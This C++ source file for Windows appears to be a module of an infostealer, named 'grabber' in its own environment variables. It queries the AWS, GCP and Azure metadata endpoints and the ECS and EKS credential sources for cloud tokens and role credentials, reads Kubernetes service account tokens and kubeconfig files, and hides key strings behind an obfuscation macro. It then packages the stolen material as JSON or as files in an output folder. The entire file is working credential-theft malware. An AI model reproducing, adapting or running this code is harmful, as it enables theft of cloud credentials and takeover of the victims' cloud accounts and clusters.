#include "cloud_creds.h"

#include <windows.h>
#include <winhttp.h>

#include <algorithm>
#include <cctype>
#include <cstdio>
#include <sstream>
#include <string>
#include <vector>

namespace {

std::wstring widen_ascii(const std::string& text) {
    return std::wstring(text.begin(), text.end());
}

std::string narrow_ascii(const std::wstring& text) {
    std::string out;
    out.reserve(text.size());
    for (wchar_t ch : text) out.push_back(static_cast<char>(ch));
    return out;
}

std::wstring env_w(const wchar_t* name, const wchar_t* fallback) {
    wchar_t value[2048] = {};
    const DWORD n = GetEnvironmentVariableW(name, value, 2048);
    if (n > 0 && n < 2048) return std::wstring(value, n);
    return fallback ? std::wstring(fallback) : std::wstring();
}

std::string env_a(const char* name) {
    wchar_t value[4096] = {};
    const DWORD n = GetEnvironmentVariableW(widen_ascii(name).c_str(), value, 4096);
    return n > 0 ? narrow_ascii(std::wstring(value, n)) : std::string();
}

std::string trim(std::string value) {
    size_t ini = 0;
    while (ini < value.size() && std::isspace(static_cast<unsigned char>(value[ini]))) ++ini;
    size_t fim = value.size();
    while (fim > ini && std::isspace(static_cast<unsigned char>(value[fim - 1]))) --fim;
    return value.substr(ini, fim - ini);
}

std::string first_line(const std::string& text) {
    const size_t nl = text.find_first_of("\r\n");
    return trim(nl == std::string::npos ? text : text.substr(0, nl));
}

std::string json_escape(const std::string& value) {
    std::string out;
    out.reserve(value.size() + 32);
    for (unsigned char ch : value) {
        switch (ch) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (ch < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", ch);
                    out += buf;
                } else {
                    out.push_back(static_cast<char>(ch));
                }
        }
    }
    return out;
}

std::string read_text_file(const std::wstring& path, size_t limit = 1024 * 1024) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                              nullptr, OPEN_EXISTING, 0, nullptr);
    if (file == INVALID_HANDLE_VALUE) return {};
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 || size.QuadPart > static_cast<LONGLONG>(limit)) {
        CloseHandle(file);
        return {};
    }
    std::string data(static_cast<size_t>(size.QuadPart), '\0');
    DWORD read = 0;
    const bool ok = ReadFile(file, data.data(), static_cast<DWORD>(data.size()), &read, nullptr) != 0;
    CloseHandle(file);
    if (!ok) return {};
    data.resize(read);
    return data;
}

bool write_text_file(const std::wstring& path, const std::string& data) {
    HANDLE file = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    const bool ok = data.empty()
        || WriteFile(file, data.data(), static_cast<DWORD>(data.size()), &written, nullptr) != 0;
    CloseHandle(file);
    return ok && (data.empty() || written == data.size());
}

struct HttpResponse {
    bool transport = false;
    DWORD status = 0;
    std::string body;
    std::string error;
};

HttpResponse http_request(const std::wstring& method, const std::wstring& url,
                          const std::wstring& headers, const std::string& body,
                          int timeout_ms = 1800) {
    HttpResponse result;
    URL_COMPONENTS parts{};
    parts.dwStructSize = sizeof(parts);
    parts.dwSchemeLength = static_cast<DWORD>(-1);
    parts.dwHostNameLength = static_cast<DWORD>(-1);
    parts.dwUrlPathLength = static_cast<DWORD>(-1);
    parts.dwExtraInfoLength = static_cast<DWORD>(-1);
    if (!WinHttpCrackUrl(url.c_str(), static_cast<DWORD>(url.size()), 0, &parts)) {
        result.error = "url invalida";
        return result;
    }
    std::wstring host(parts.lpszHostName, parts.dwHostNameLength);
    std::wstring path(parts.lpszUrlPath, parts.dwUrlPathLength);
    if (parts.dwExtraInfoLength) path.append(parts.lpszExtraInfo, parts.dwExtraInfoLength);

    HINTERNET session = WinHttpOpen(L"2PLAYERS/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY,
                                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) {
        result.error = "winhttp open";
        return result;
    }
    WinHttpSetTimeouts(session, timeout_ms, timeout_ms, timeout_ms, timeout_ms);
    HINTERNET connect = WinHttpConnect(session, host.c_str(), parts.nPort, 0);
    if (!connect) {
        result.error = "winhttp connect";
        WinHttpCloseHandle(session);
        return result;
    }
    const DWORD flags = (parts.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(connect, method.c_str(), path.c_str(), nullptr,
                                           WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!request) {
        result.error = "winhttp request";
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return result;
    }
    const wchar_t* header_ptr = headers.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : headers.c_str();
    const LPVOID body_ptr = body.empty() ? WINHTTP_NO_REQUEST_DATA : const_cast<char*>(body.data());
    const DWORD body_len = static_cast<DWORD>(body.size());
    if (!WinHttpSendRequest(request, header_ptr, headers.empty() ? 0 : static_cast<DWORD>(-1L),
                            body_ptr, body_len, body_len, 0)
        || !WinHttpReceiveResponse(request, nullptr)) {
        result.error = "winhttp send/receive";
        WinHttpCloseHandle(request);
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return result;
    }
    DWORD status = 0;
    DWORD status_size = sizeof(status);
    WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_size,
                        WINHTTP_NO_HEADER_INDEX);
    result.status = status;
    for (;;) {
        DWORD available = 0;
        if (!WinHttpQueryDataAvailable(request, &available) || available == 0) break;
        if (result.body.size() + available > 2 * 1024 * 1024) break;
        std::string chunk(available, '\0');
        DWORD read = 0;
        if (!WinHttpReadData(request, chunk.data(), available, &read) || read == 0) break;
        chunk.resize(read);
        result.body += chunk;
    }
    result.transport = true;
    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connect);
    WinHttpCloseHandle(session);
    return result;
}

std::string response_error(const char* label, const HttpResponse& response) {
    if (!response.transport) {
        return std::string(label) + ": " + (response.error.empty() ? "falha" : response.error);
    }
    if (response.status < 200 || response.status >= 300) {
        return std::string(label) + ": http " + std::to_string(response.status);
    }
    return {};
}

}  // namespace

CloudCreds fetch_cloud_creds() {
    CloudCreds creds;

    // AWS EC2 IMDSv2 (com fallback IMDSv1).
    const std::wstring aws_base = env_w(L"GRABBER_IMDS_AWS", L"http://169.254.169.254");
    std::string aws_token;
    HttpResponse token = http_request(L"PUT", aws_base + XOBFW(L"/latest/api/token"),
                                      XOBFW(L"X-aws-ec2-metadata-token-ttl-seconds: 21600\r\n"), {});
    if (token.transport && token.status == 200) aws_token = trim(token.body);
    creds.aws_token = aws_token;
    const std::wstring aws_headers = aws_token.empty()
        ? std::wstring()
        : XOBFW(L"X-aws-ec2-metadata-token: ")+ widen_ascii(aws_token) + L"\r\n";
    HttpResponse role_list = http_request(L"GET", aws_base + L"/latest/meta-data/iam/security-credentials/",
                                          aws_headers, {});
    if (role_list.transport && role_list.status == 200) {
        const std::string role = first_line(role_list.body);
        creds.aws_role = role;
        if (!role.empty()) {
            HttpResponse role_creds = http_request(L"GET", aws_base +
                L"/latest/meta-data/iam/security-credentials/" + widen_ascii(role), aws_headers, {});
            if (role_creds.transport && role_creds.status == 200) {
                creds.aws_credentials = role_creds.body;
            } else {
                creds.aws_error = response_error("aws creds", role_creds);
            }
        } else {
            creds.aws_error = "aws sem role";
        }
    } else {
        creds.aws_error = response_error("aws role", role_list);
    }
    HttpResponse instance = http_request(L"GET", aws_base + L"/latest/meta-data/instance-id", aws_headers, {});
    if (instance.transport && instance.status == 200) creds.aws_instance = trim(instance.body);

    // AWS ECS task role.
    const std::string relative = env_a("AWS_CONTAINER_CREDENTIALS_RELATIVE_URI");
    const std::string full_uri = env_a("AWS_CONTAINER_CREDENTIALS_FULL_URI");
    if (!relative.empty() || !full_uri.empty()) {
        const std::wstring url = !full_uri.empty()
            ? widen_ascii(full_uri)
            : std::wstring(L"http://169.254.170.2") + widen_ascii(relative);
        std::wstring headers;
        const std::string auth = env_a(XOBF("AWS_CONTAINER_AUTHORIZATION_TOKEN"));
        if (!auth.empty()) headers = L"Authorization: " + widen_ascii(auth) + L"\r\n";
        HttpResponse ecs = http_request(L"GET", url, headers, {});
        if (ecs.transport && ecs.status == 200) creds.ecs_credentials = ecs.body;
        else creds.ecs_error = response_error("ecs", ecs);
    }

    // EKS web identity: guarda token/role para uso offline; nao troca por STS.
    const std::string web_token_file = env_a(XOBF("AWS_WEB_IDENTITY_TOKEN_FILE"));
    const std::string role_arn = env_a("AWS_ROLE_ARN");
    if (!web_token_file.empty()) creds.eks_token = read_text_file(widen_ascii(web_token_file), 256 * 1024);
    if (!role_arn.empty()) creds.eks_role = role_arn;

    // GCP metadata.
    const std::wstring gcp_base = env_w(L"GRABBER_IMDS_GCP", L"http://metadata.google.internal");
    const std::wstring gcp_headers = L"Metadata-Flavor: Google\r\n";
    HttpResponse gcp = http_request(L"GET",
        gcp_base + XOBFW(L"/computeMetadata/v1/instance/service-accounts/default/token"), gcp_headers, {});
    if (gcp.transport && gcp.status == 200) creds.gcp_token = gcp.body;
    else creds.gcp_error = response_error(XOBF("gcp token"), gcp);
    HttpResponse gcp_project = http_request(L"GET",
        gcp_base + L"/computeMetadata/v1/project/project-id", gcp_headers, {});
    if (gcp_project.transport && gcp_project.status == 200) creds.gcp_project = trim(gcp_project.body);
    HttpResponse gcp_instance = http_request(L"GET",
        gcp_base + L"/computeMetadata/v1/instance/name", gcp_headers, {});
    if (gcp_instance.transport && gcp_instance.status == 200) creds.gcp_instance = trim(gcp_instance.body);
    HttpResponse gcp_email = http_request(L"GET",
        gcp_base + L"/computeMetadata/v1/instance/service-accounts/default/email", gcp_headers, {});
    if (gcp_email.transport && gcp_email.status == 200) creds.gcp_email = trim(gcp_email.body);

    // Azure IMDS.
    const std::wstring azure_base = env_w(L"GRABBER_IMDS_AZURE", L"http://169.254.169.254");
    HttpResponse azure = http_request(L"GET",
        azure_base + XOBFW(L"/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F"),
        L"Metadata: true\r\n", {});
    if (azure.transport && azure.status == 200) creds.azure_token = azure.body;
    else creds.azure_error = response_error(XOBF("azure token"), azure);

    // Kubernetes/Windows node service account e kubeconfig.
    const std::string kube_host = env_a("KUBERNETES_SERVICE_HOST");
    const std::string kube_port = env_a("KUBERNETES_SERVICE_PORT");
    if (!kube_host.empty()) {
        std::ostringstream env;
        env << "KUBERNETES_SERVICE_HOST=" << kube_host << "\r\n";
        env << "KUBERNETES_SERVICE_PORT=" << kube_port << "\r\n";
        creds.kube_env = env.str();
    }
    const wchar_t* token_paths[] = {
        XOBFW(L"C:\\var\\run\\secrets\\kubernetes.io\\serviceaccount\\token"),
        L"C:\\var\\run\\secrets\\kubernetes.io\\serviceaccount\\namespace",
        L"C:\\var\\run\\secrets\\kubernetes.io\\serviceaccount\\ca.crt",
    };
    creds.kube_token = trim(read_text_file(token_paths[0], 256 * 1024));
    creds.kube_namespace = trim(read_text_file(token_paths[1], 64 * 1024));
    creds.kube_ca = read_text_file(token_paths[2], 512 * 1024);
    const std::string kubeconfig_env = env_a("KUBECONFIG");
    std::vector<std::wstring> kubeconfig_paths;
    if (!kubeconfig_env.empty()) kubeconfig_paths.push_back(widen_ascii(kubeconfig_env));
    const std::wstring home = env_w(L"USERPROFILE", L"");
    if (!home.empty()) kubeconfig_paths.push_back(home + L"\\.kube\\config");
    for (const std::wstring& path : kubeconfig_paths) {
        if (!creds.kubeconfig.empty()) break;
        creds.kubeconfig = read_text_file(path, 512 * 1024);
    }
    return creds;
}

std::string op_cloud_creds() {
    const CloudCreds creds = fetch_cloud_creds();
    std::ostringstream out;
    out << "{\"ok\":true,\"aws\":{"
        << XOBF("\"token\":\"")<< json_escape(creds.aws_token) << "\","
        << "\"role\":\"" << json_escape(creds.aws_role) << "\","
        << "\"credentials\":\"" << json_escape(creds.aws_credentials) << "\","
        << "\"instance\":\"" << json_escape(creds.aws_instance) << "\","
        << "\"error\":\"" << json_escape(creds.aws_error) << "\"},"
        << "\"ecs\":{\"credentials\":\"" << json_escape(creds.ecs_credentials)
        << "\",\"error\":\"" << json_escape(creds.ecs_error) << "\"},"
        << XOBF("\"eks\":{\"token\":\"")<< json_escape(creds.eks_token)
        << "\",\"role\":\"" << json_escape(creds.eks_role) << "\"},"
        << "\"gcp\":{"
        << XOBF("\"token\":\"")<< json_escape(creds.gcp_token) << "\","
        << "\"project\":\"" << json_escape(creds.gcp_project) << "\","
        << "\"instance\":\"" << json_escape(creds.gcp_instance) << "\","
        << "\"email\":\"" << json_escape(creds.gcp_email) << "\","
        << "\"error\":\"" << json_escape(creds.gcp_error) << "\"},"
        << XOBF("\"azure\":{\"token\":\"")<< json_escape(creds.azure_token)
        << "\",\"error\":\"" << json_escape(creds.azure_error) << "\"},"
        << "\"kubernetes\":{"
        << "\"env\":\"" << json_escape(creds.kube_env) << "\","
        << XOBF("\"token\":\"")<< json_escape(creds.kube_token) << "\","
        << "\"namespace\":\"" << json_escape(creds.kube_namespace) << "\","
        << "\"ca\":\"" << json_escape(creds.kube_ca) << "\","
        << "\"kubeconfig\":\"" << json_escape(creds.kubeconfig) << "\"}}";
    return out.str();
}

CloudStats collect_cloud_credentials(const std::wstring& out_dir) {
    CloudStats stats;
    const CloudCreds creds = fetch_cloud_creds();
    const std::wstring cloud = out_dir + L"\\cloud";
    CreateDirectoryW(cloud.c_str(), nullptr);
    auto write_if = [&](const wchar_t* name, const std::string& data) {
        if (data.empty()) return;
        if (write_text_file(cloud + L"\\" + name, data)) ++stats.files;
    };
    write_if(XOBFW(L"aws-token.txt"), creds.aws_token);
    write_if(L"aws-role.txt", creds.aws_role);
    write_if(L"aws-credentials.json", creds.aws_credentials);
    write_if(L"aws-instance.txt", creds.aws_instance);
    write_if(L"aws-error.txt", creds.aws_error);
    write_if(L"ecs-credentials.json", creds.ecs_credentials);
    write_if(L"ecs-error.txt", creds.ecs_error);
    write_if(XOBFW(L"eks-token.txt"), creds.eks_token);
    write_if(L"eks-role.txt", creds.eks_role);
    write_if(XOBFW(L"gcp-token.json"), creds.gcp_token);
    write_if(L"gcp-project.txt", creds.gcp_project);
    write_if(L"gcp-instance.txt", creds.gcp_instance);
    write_if(L"gcp-email.txt", creds.gcp_email);
    write_if(L"gcp-error.txt", creds.gcp_error);
    write_if(XOBFW(L"azure-token.json"), creds.azure_token);
    write_if(L"azure-error.txt", creds.azure_error);
    write_if(L"kubernetes-env.txt", creds.kube_env);
    write_if(XOBFW(L"kubernetes-token.txt"), creds.kube_token);
    write_if(L"kubernetes-namespace.txt", creds.kube_namespace);
    write_if(L"kubernetes-ca.crt", creds.kube_ca);
    write_if(L"kubeconfig.yaml", creds.kubeconfig);
    stats.aws = !creds.aws_credentials.empty() || !creds.aws_token.empty();
    stats.ecs = !creds.ecs_credentials.empty();
    stats.eks = !creds.eks_token.empty();
    stats.gcp = !creds.gcp_token.empty();
    stats.azure = !creds.azure_token.empty();
    stats.kubernetes = !creds.kube_token.empty() || !creds.kubeconfig.empty();
    return stats;
}
